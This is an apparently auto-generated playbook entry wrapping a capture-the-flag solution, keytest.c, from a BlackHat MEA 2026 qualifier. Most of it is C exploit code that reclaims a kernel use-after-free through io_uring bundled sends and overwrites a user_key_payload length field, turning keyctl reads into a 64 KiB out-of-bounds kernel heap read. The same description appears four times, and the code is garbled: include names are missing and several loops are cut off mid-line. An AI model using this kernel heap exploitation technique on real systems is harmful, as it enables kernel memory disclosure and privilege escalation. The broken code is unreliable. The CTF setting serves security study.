# keytest

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E55DFCE5520E20E4`
> Repository: silentzer0/BlackHat-MEA-Quals-2026-Writeups
> Original path: pwn/bug-where/solution/keytest.c
> Source: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/bug-where/solution/keytest.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Unknown
**Difficulty:** 

## Description

Prove the UAF reclaim using a kmalloc'd victim: struct user_key_payload.
 *
 *   struct user_key_payload { struct rcu_head rcu;      // 0..15
 *                             unsigned short datalen;   // 16
 *                             char data[] __aligned(8); // 24 }
 *
 * add_key("user", ..., 168 bytes) -> kmalloc(192), same cache as a 12-iovec
 * array.  Overwriting datalen with 0xffff turns keyctl(KEYCTL_READ) into a
 * 64 KiB out-of-bounds heap read.

## Concept

Prove the UAF reclaim using a kmalloc'd victim: struct user_key_payload.
 *
 *   struct user_key_payload { struct rcu_head rcu;      // 0..15
 *                             unsigned short datalen;   // 16
 *                             char data[] __aligned(8); // 24 }
 *
 * add_key("user", ..., 168 bytes) -> kmalloc(192), same cache as a 12-iovec
 * array.  Overwriting datalen with 0xffff turns keyctl(KEYCTL_READ) into a
 * 64 KiB out-of-bounds heap read.

## Objective

Use the documented keytest script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- keytest
- binary_exploitation

## Phases

### analysis: Review the documented script

Prove the UAF reclaim using a kmalloc'd victim: struct user_key_payload.
 *
 *   struct user_key_payload { struct rcu_head rcu;      // 0..15
 *                             unsigned short datalen;   // 16
 *                             char data[] __aligned(8); // 24 }
 *
 * add_key("user", ..., 168 bytes) -> kmalloc(192), same cache as a 12-iovec
 * array.  Overwriting datalen with 0xffff turns keyctl(KEYCTL_READ) into a
 * 64 KiB out-of-bounds heap read.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: keytest

Run the documented keytest script with challenge-specific values.

```c
/* Prove the UAF reclaim using a kmalloc'd victim: struct user_key_payload.
 *
 *   struct user_key_payload { struct rcu_head rcu;      // 0..15
 *                             unsigned short datalen;   // 16
 *                             char data[] __aligned(8); // 24 }
 *
 * add_key("user", ..., 168 bytes) -> kmalloc(192), same cache as a 12-iovec
 * array.  Overwriting datalen with 0xffff turns keyctl(KEYCTL_READ) into a
 * 64 KiB out-of-bounds heap read.
 */
#include "iou.h"
#include 
#include 

#define BGID		0
#define RING_ENTS	64
#define VEC_N		12		/* 192 bytes */
#define PAYLOAD		168		/* 24 + 168 = 192 */
#define NTRY		32

static struct ring r;
static struct io_uring_buf_ring *br;
static unsigned pub_tail;
static char *bufmem;

static void die(const char *m) { perror(m); _exit(1); }

static void publish(const unsigned long *addr, const unsigned *len, unsigned n)
{
	unsigned mask = RING_ENTS - 1, i;
	for (i = 0; i bufs[(pub_tail + i) & mask];
		b->addr = addr[i]; b->len = len[i]; b->bid = i;
	}
	pub_tail += n;
	__atomic_store_n(&br->tail, pub_tail, __ATOMIC_RELEASE);
}

static int bundled_send(int sock)
{
	struct io_uring_sqe *sqe = ring_get_sqe(&r);
	struct io_uring_cqe cqe;
	sqe->opcode = IORING_OP_SEND; sqe->fd = sock; sqe->len = 0;
	sqe->flags = IOSQE_BUFFER_SELECT; sqe->buf_group = BGID;
	sqe->ioprio = IORING_RECVSEND_BUNDLE; sqe->msg_flags = MSG_DONTWAIT;
	if (ring_submit_wait(&r, 1, 1)  no free */
	publish(addr, len, 3);
	printf("[+] overwrite res=%d\n", bundled_send(sv[0]));

	for (i = 0; i  PAYLOAD) {
			int j;
			printf("[*] key %d datalen now %ld -> OOB read works\n", i, n);
			for (j = 0; j > 48) == 0xffff)
					printf("    +%04d: %016lx\n", PAYLOAD + j*8, q);
			}
			return 0;
		}
	}
	printf("[-] no key was hit\n");
	return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `silentzer0/BlackHat-MEA-Quals-2026-Writeups`
- Path: `pwn/bug-where/solution/keytest.c`
- Commit: `5d4a24c41fa92d292ebdf54de5c030b1b0e54f78`
- URL: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/bug-where/solution/keytest.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
